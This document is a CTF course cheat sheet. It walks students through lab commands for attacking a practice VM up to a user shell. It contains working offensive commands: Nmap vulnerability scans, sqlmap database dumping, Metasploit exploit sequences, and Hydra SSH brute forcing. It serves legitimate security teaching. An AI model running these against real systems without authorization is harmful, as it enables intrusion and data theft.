# CTF Project Playbook - Commands You Already Used in the Labs

> Use this as the main project cheat sheet. It uses the course tools and command patterns from Labs 1-10. Replace only values inside `<...>` with evidence from your own CTF VM. It ends after you get a user shell. Do not start privilege escalation from this file.

## Ctrl+F map

| If you are at this point | Ctrl+F |
|---|---|
| Start from zero / find target IP | `[L6-A] FIND TARGET` |
| Have target IP / scan ports | `[L6-B] NMAP` |
| Saw web port | `[L6-C] HTTP` |
| Saw DNS, SMB, or FTP | `[L6-D] SERVICE ENUM` |
| Need hidden web folders/files | `[L7-A] FFUF DIRB` |
| Need web technology/vulnerability leads | `[L7-B] NUCLEI NIKTO WPSCAN` |
| Need to inspect a request | `[L9-A] BURP DEVTOOLS` |
| Saw `id=` or a SQL parameter | `[L9-B] SQLMAP` |
| Found a username/hash/key | `[L8-C] CREDS HASHES` |
| Version/CVE or known service weakness | `[L8-A] METASPLOIT` |
| Have a user shell | `[END] USER PROOF` |
| Need the purpose of a specific lab | `[LAB 1]` through `[LAB 10]` |

---

## The project pipeline - use the labs in this order

```text
TARGET IP
   |
   v
Lab 6: netdiscover / Nmap / DNS / SMB / netcat
   |
   v
Lab 7: ffuf / Nuclei / Nikto / WPScan
   |
   v
Lab 9: Browser DevTools / Burp / dirb / sqlmap
   |
   v
Lab 8: Metasploit or validated service path / credentials
   |
   v
USER SHELL -> record proof -> hand off for privilege escalation later
```

### The rule that saves time

**Every command must use something you just discovered.**

Examples:

- `netdiscover` gives an IP. Put that IP into `nmap`.
- `nmap -sV` gives a web port/version. Put that URL into `ffuf`, `dirb`, `nuclei`, or `nikto`.
- `ffuf` gives a directory/login page. Put that exact URL into the browser or Burp.
- Burp gives a parameter such as `id=1`. Put that exact URL into `sqlmap`.
- A scan/banner gives an exact product version. Use it in Metasploit `search` or your CVE research.
- A discovered username/password/key goes into the matching service, such as SSH.

Never jump from “port is open” straight to a random exploit.

---

## [L6-A] FIND TARGET - Lab 6 and Lab 8 Raven1

### 1. Check your Kali subnet

```bash
ip a
```

Find the address on `eth0`, for example `192.168.254.129/24`. Your network range is then `192.168.254.0/24`.

### 2. Find the vulnerable VM

This is the exact style used in the Raven1 and Lab 9 walkthroughs:

```bash
sudo netdiscover -r 192.168.254.0/24
```

Or use the Lab 6 ARP tool:

```bash
sudo arp-scan -l
```

Or use the Lab 6 fping sweep:

```bash
fping -g 192.168.254.0/24 -a 2>/dev/null
```

### What you expect

You should see an IP different from Kali that appears to be the victim VM. Write it down as `<TARGET_IP>`.

### Then do this

Go to `[L6-B] NMAP` and replace `<TARGET_IP>` everywhere with that IP.

### If nothing appears

Check that Kali and the victim VM are both running and both use **NAT**, as the project brief requires. Run `ip a` again and use the subnet Kali actually shows.

---

## [L6-B] NMAP - Lab 6, Lab 8, and Lab 9

### 1. Start with the familiar detailed scan from Lab 9

```bash
nmap -A -v <TARGET_IP>
```

### What you expect

Look for lines such as:

```text
22/tcp   open  ssh
80/tcp   open  http
445/tcp  open  microsoft-ds
```

Also look for product/version text, web titles, redirects, hostnames, and Nmap script output.

### Then choose the next command from the output

| Nmap result | Your next step |
|---|---|
| `80/tcp`, `443/tcp`, `8080/tcp`, or `http` | `[L6-C] HTTP` |
| `53/tcp` or `53/udp` | `[L6-D] SERVICE ENUM` → DNS |
| `139/tcp`, `445/tcp`, `Samba`, or `microsoft-ds` | `[L6-D] SERVICE ENUM` → SMB |
| `21/tcp` or `ftp` | `[L6-D] SERVICE ENUM` → FTP |
| `22/tcp` or `ssh` | Record version. Continue checking other ports for a credential/key clue |
| Version that appears old / vulnerable | `[L8-A] METASPLOIT` only after you confirm the version and prerequisites |

### If you need more port coverage

From Lab 6:

```bash
nmap -p- <TARGET_IP>
nmap -sV <TARGET_IP>
nmap -O <TARGET_IP>
```

If the target does not answer ping but you know the IP is correct:

```bash
nmap -sX -p- -Pn <TARGET_IP>
```

### Save

Take a screenshot and write a short table:

```text
Port | Service | Version/banner | What I will try next
```

---

## [L6-C] HTTP - Lab 6 netcat and Lab 10 curl

If Nmap says port 80 is open, begin with the browser. Then use the exact Lab 6 netcat check to see the raw response:

```bash
nc <TARGET_IP> 80
```

Type this, then press Enter twice:

```text
GET / HTTP/1.0

```

### What you expect

You should see an HTTP status line, headers, and HTML.

| You see | What it tells you | Then |
|---|---|---|
| `HTTP/1.1 200 OK` | The page exists | Open it in Firefox, then `[L7-A] FFUF DIRB` |
| `301` or `302` with `Location:` | The server wants another path/hostname | Copy the Location value into browser/curl |
| `401 Unauthorized` | Login/access control exists | Find the login page and use `[L9-A] BURP DEVTOOLS` |
| `403 Forbidden` | Path exists but access is denied | Record the path, then enumerate surrounding content with `[L7-A] FFUF DIRB` |

### Curl commands from Lab 10

```bash
curl -I http://<TARGET_IP>
curl -v http://<TARGET_IP>/
curl -o home.html http://<TARGET_IP>/
curl -O http://<TARGET_IP>/robots.txt
```

`-I` shows headers. `-v` shows request/response details. `-o` gives your own local name. `-O` keeps the remote filename.

### Then do this

If you find a real page, directory, login form, or application name, go to `[L7-A] FFUF DIRB`.

---

## [L6-D] SERVICE ENUM - DNS, SMB, FTP

### DNS - Labs 5 and 6

Use when Nmap shows DNS or your CTF gives a domain name.

```bash
dnsrecon -t crt -d <DOMAIN_NAME>
dnsenum --threads 10 --file /usr/share/dnsenum/dns.txt --subfile <DOMAIN_NAME>
```

**Look for:** CNAMEs, subdomains, names that point to the CTF target, or a web hostname.

**Then:** add a CTF hostname to `/etc/hosts` if needed, open it in Firefox, then `[L7-A] FFUF DIRB`.

### SMB - Lab 6 and Lab 8

```bash
nmap --script smb-enum-*.nse -p445 <TARGET_IP>
enum4linux -a <TARGET_IP>
```

For the Lab 8 Windows/SMB check:

```bash
sudo nmap --script vuln <TARGET_IP>
nmap --script=smb* <TARGET_IP>
```

**Look for:** share names, users, workgroup/domain, SMB version, readable files, and precise vulnerability-script findings.

**Then:** if you find a file, credential, username, or version, go to `[L8-C] CREDS HASHES` or `[L8-A] METASPLOIT`.

### FTP - Lab 6 netcat exercise

```bash
nc <TARGET_IP> 21
```

**Look for:** the welcome/banner line. It may reveal the service and version.

**Then:** record it. If it gives a version, use `[L8-A] METASPLOIT` or CVE research. If it gives a credential/file clue, use `[L8-C] CREDS HASHES`.

---

## [L7-A] FFUF DIRB - find web directories, files, and login pages

### 1. Start with the Lab 7 ffuf command

```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt -u http://<TARGET_IP>/FUZZ
```

If the application is under a path, include it:

```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt -u http://<TARGET_IP>/wordpress/FUZZ
```

### What you expect

Results with status, size, words, lines, and a path.

| You see | What to do next |
|---|---|
| `200` with a new path | Open that exact path in the browser |
| `301/302` directory redirect | Open the redirected directory with the trailing slash |
| Login path | `[L9-A] BURP DEVTOOLS` |
| `uploads`, `backup`, `admin`, `wordpress`, API/documentation path | Open it manually, screenshot it, then decide whether it gives a parameter, upload, credentials, or product/version clue |
| Hundreds of identical-looking results | Use Lab 7 auto-calibration |

### 2. If results are noisy, use Lab 7 auto calibration

```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt -u http://<TARGET_IP>/FUZZ -ac
```

### 3. If you find a directory, recurse only when useful

```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt -u http://<TARGET_IP>/FUZZ -recursion -recursion-depth 2
```

### 4. Use DIRB as in Lab 9

```bash
dirb http://<TARGET_IP>
```

### Then do this

Use the exact discovered URL in your browser. If it contains a login, parameter, upload, or application function, go to `[L9-A] BURP DEVTOOLS`.

---

## [L7-B] NUCLEI NIKTO WPSCAN - validate web technology and scan leads

### Nuclei - Lab 7

Start with technology detection:

```bash
nuclei -u http://<TARGET_IP> -t http/technologies
```

If Nmap/ffuf says Apache or WordPress:

```bash
nuclei -u http://<TARGET_IP> -tags apache
nuclei -u http://<TARGET_IP> -tags apache,wordpress
```

If you want only the high-severity lab patterns:

```bash
nuclei -u http://<TARGET_IP> -severity medium,critical
```

### Nikto - Lab 7

```bash
sudo nikto -h <TARGET_IP> -Tuning 1
sudo nikto -h <TARGET_IP> -Cgidirs all
```

### WPScan - Lab 7 and Lab 8 Raven1

Only use this if you found WordPress:

```bash
wpscan --url http://<TARGET_IP>/wordpress --api-token <API_TOKEN>
wpscan --url http://<TARGET_IP>/wordpress -e u --api-token <API_TOKEN>
wpscan --url http://<TARGET_IP> --wp-content-dir -ep -et -eu
```

### What scanner output means

| Output | Next action |
|---|---|
| Product/technology | Add it to your Nmap table and check the exact version manually |
| Vulnerability/CVE/template name | Read conditions. Check version, configuration, and endpoint before claiming it applies |
| WordPress users/theme/plugins | Record the exact evidence. A username becomes a clue for `[L8-C] CREDS HASHES` |
| Dangerous file/CGI/path | Open it manually, then `[L9-A] BURP DEVTOOLS` if it accepts input |

**Important:** Scanner output is a lead. It becomes a finding after you can show the actual affected component and prerequisite.

---

## [L9-A] BURP DEVTOOLS - understand the request before changing it

### Browser DevTools - Lab 9 phase 1

Open the target page, press `F12`, select **Network**, reload, and inspect a request.

Write down the exact:

```text
URL | method | query parameters | POST body | cookies | status | response
```

### Burp Suite - Lab 9 phase 3

```bash
burpsuite
```

Use the Burp built-in browser from **Proxy**. Start a temporary project with Burp defaults.

1. Browse normally first.
2. Find the request in Proxy/HTTP history.
3. Save one normal request/response.
4. Send a copy to Repeater.
5. Change only one field at a time and compare response.

| You see in the request | Then |
|---|---|
| `id=1`, `cat.php?id=1`, or another database-looking parameter | `[L9-B] SQLMAP` |
| Login POST fields | Record names, error response, cookies, and content type. Use a CTF-supplied credential clue if available |
| File/page parameter | Record the original request and response, then use the course LFI/directory-traversal lab logic |
| Upload multipart request | Record filename, type, response, and returned path |
| Reflected field | Record where it appears in the page for the XSS lab analysis |

---

## [L9-B] SQLMAP - use the URL Burp or the app actually gave you

The Lab 9 example was:

```bash
sqlmap -u http://192.168.254.133/cat.php?id=1 --dbs --batch
```

For your CTF, change only the target URL and keep the parameter you discovered:

```bash
sqlmap -u http://<TARGET_IP>/cat.php?id=1 --dbs --batch
```

### What you expect

If the parameter is vulnerable, sqlmap identifies it and may list databases.

### Then do this

Use the database name from your own output, as Lab 9 did:

```bash
sqlmap -u http://<TARGET_IP>/cat.php?id=1 -D <DATABASE_NAME> --dump-all --batch
```

| Result | Next |
|---|---|
| Database/data found | Save output. Look for CTF user/credential clues, then `[L8-C] CREDS HASHES` |
| Not injectable | Record it as a failed path and return to other ffuf/Nuclei/Burp evidence |
| Error or unexpected result | Verify the exact URL, parameter, and page behavior in Burp before retrying |

---

## [L8-A] METASPLOIT - follow the Lab 8 sequence

Use this only after Nmap, a banner, a scanner, or research shows a particular service and version that match a known CTF route.

```bash
msfconsole
```

Inside Metasploit, use the familiar sequence:

```text
search <PRODUCT_OR_CVE>
info <MODULE>
use <MODULE>
show options
set RHOSTS <TARGET_IP>
set RPORT <TARGET_PORT>
run
```

### Example of choosing the search term

| Your evidence | Metasploit search |
|---|---|
| Nmap says vsftpd 2.3.4 | `search vsftpd 2.3.4` |
| Nmap says VNC and Lab 8 asks VNC | `search vnc_login` |
| Nmap/NSE supports a specific CVE | `search CVE_NUMBER` |

### What you expect

`info` tells you the conditions. `show options` tells you what must be set. A session is success only after it opens against your assigned CTF target.

| Result | Then |
|---|---|
| Conditions do not match | Stop. Record why. Return to Nmap/service evidence |
| `session ... opened` | `[END] USER PROOF` |
| Module error/failure | Save console output, module name, RHOSTS/RPORT, and return to another service branch |

---

## [L8-C] CREDS HASHES - Lab 8 Raven1

### If you found a username/password or private key

Use it only with the matching service. For SSH:

```bash
ssh <USERNAME>@<TARGET_IP>
```

With a private key:

```bash
chmod 600 <KEY_FILE>
ssh -i <KEY_FILE> <USERNAME>@<TARGET_IP>
```

### If the CTF gives you username and password wordlists for SSH

The Lab 8 Raven1 command was:

```bash
hydra -L user.txt -P 10k-most-common.txt ssh://<TARGET_IP>
```

Only do this when the CTF setup and supplied wordlists make it an intended task. If Hydra identifies a credential, verify it once with SSH.

### If you have a supplied hash file

The Lab 8 Raven1 command was:

```bash
john <hashfile.txt>
```

If John recovers a password, test it only on the service/account that the CTF evidence connects to it.

### Then

Any successful SSH login or authorized application session goes to `[END] USER PROOF`.

---

## [END] USER PROOF - stop here for now

Once you obtain a user shell, record these immediately:

```bash
id
whoami
hostname
pwd
```

### What success looks like

```text
uid=1000(username) gid=1000(username) groups=...
username
target-hostname
/home/username
```

Take a screenshot. Save the exact route that led here:

```text
Target IP -> Nmap port/service -> evidence -> tool/module/request -> account obtained -> id output
```

This ends Phase 1. Do not mix this user proof with later root proof in the report.

---

# What each lab taught us

## [LAB 1] Linux command line

You practiced navigation, hidden files, system information, redirection, `grep`, `awk`, `sed`, `cut`, wordlists, and file searching. In the project, use these to read scan output, organize evidence, search downloaded files, and explain results.

## [LAB 2] Bash scripting

You built scripts with input, variables, conditions, arguments, loops, output, and a basic Nmap port-scan script. In the project, use this to automate repeated checks only after you first understand the manual command.

## [LAB 3] Notes and WEP concepts

You used Obsidian/CherryTree for notes and learned monitor mode, `airmon-ng`, `airodump-ng`, `aireplay-ng`, and `aircrack-ng`. The project VM is a NAT Linux target, so the wireless commands are usually not the project path. The note-taking workflow is essential for your report.

## [LAB 4] WPA, Wifite, Evil Twin

You captured WPA handshakes, used wordlists with `aircrack-ng`/Hashcat, used `wifite`, and learned Evil Twin/Airgeddon concepts. These apply only if the project explicitly gives you wireless scope or a capture. They do not replace the VM network pipeline.

## [LAB 5] Reconnaissance

You used DNS recon with `dnsenum` and `dnsrecon`, plus Google dorks, Shodan, and Maltego. Use this in the project only when you have an assigned domain, hostname, or external-recon scope. Record sources and timestamps.

## [LAB 6] Scanning and enumeration

You found hosts with `fping`, `arp-scan`, and `netdiscover`, scanned with Nmap, enumerated DNS and SMB, spoke HTTP/FTP with `nc`, and used web content discovery. This is the first project stage and tells you what to investigate.

## [LAB 7] Vulnerability scanning

You used ffuf, Nuclei, Nessus, Nikto, and WPScan. These turn known services into prioritized leads. Their results must be verified against actual version/configuration evidence.

## [LAB 8] Endpoint attacks

You used Nmap results to select a validated route, then used Metasploit, Hydra, John, and service-specific evidence. This is the bridge from a confirmed weakness or credential clue to a user session.

## [LAB 9] Web and database attacks

You used DevTools, Burp, dirb, sqlmap, XSS, CSRF, and local-file-inclusion concepts. This is the project path when Nmap shows a web application. Start by capturing a normal request and use its exact URL/parameter.

## [LAB 10] HTTP, browser, and web-server behavior

You used curl, headers, downloads, directory traversal/LFI, BeEF concepts, remote command execution, and file-upload concepts. Use curl and Burp to understand HTTP behavior. Preserve each request and response as report evidence.

---

## Evidence note for every command

```text
Lab/tool:
Goal:
Command used:
Target:
What appeared:
What this told us:
Next command and why:
Screenshot/output filename:
Exact source citation:
```

This gives you the exact project story: what you saw, why you chose the next command, what succeeded, and what failed.

